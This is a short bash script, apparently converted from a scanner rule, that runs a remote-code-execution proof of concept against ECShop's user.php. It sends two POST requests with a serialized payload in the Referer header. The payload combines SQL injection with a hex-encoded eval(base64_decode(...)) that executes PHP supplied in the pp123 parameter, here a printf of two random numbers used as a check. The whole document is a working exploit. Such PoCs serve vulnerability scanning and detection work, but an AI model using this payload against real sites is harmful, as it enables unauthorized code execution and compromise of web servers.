#!/bin/bash
# Converted from pocs\ecshop-rce.yml

r1=$(( $RANDOM % (44800 - 40000) + 40000 ))
r2=$(( $RANDOM % (44800 - 40000) + 40000 ))

echo "Using ./bin/httpie.exe to run rule v2x0..."
./bin/httpie.exe POST "$1/user.php" "Content-Type:application/x-www-form-urlencoded" "Referer:554fcae493e564ee0dc75bdf2ebf94caads|a:2:{s:3:"num";s:193:"*/SELECT 1,0x2d312720554e494f4e2f2a,2,4,5,6,7,8,0x7b24617364275d3b6576616c09286261736536345f6465636f64650928275a585a686243676b5831425055315262634841784d6a4e644b54733d2729293b2f2f7d787878,10-- -";s:2:"id";s:11:"-1' UNION/*";}554fcae493e564ee0dc75bdf2ebf94ca" "action=login&pp123=printf($r1*$r2);"

echo "Using ./bin/httpie.exe to run rule v3x0..."
./bin/httpie.exe POST "$1/user.php" "Content-Type:application/x-www-form-urlencoded" "Referer:45ea207d7a2b68c49582d2d22adf953aads|a:2:{s:3:"num";s:193:"*/SELECT 1,0x2d312720554e494f4e2f2a,2,4,5,6,7,8,0x7b24617364275d3b6576616c09286261736536345f6465636f64650928275a585a686243676b5831425055315262634841784d6a4e644b54733d2729293b2f2f7d787878,10-- -";s:2:"id";s:11:"-1' UNION/*";}45ea207d7a2b68c49582d2d22adf953aads" "action=login&pp123=printf($r1*$r2);"
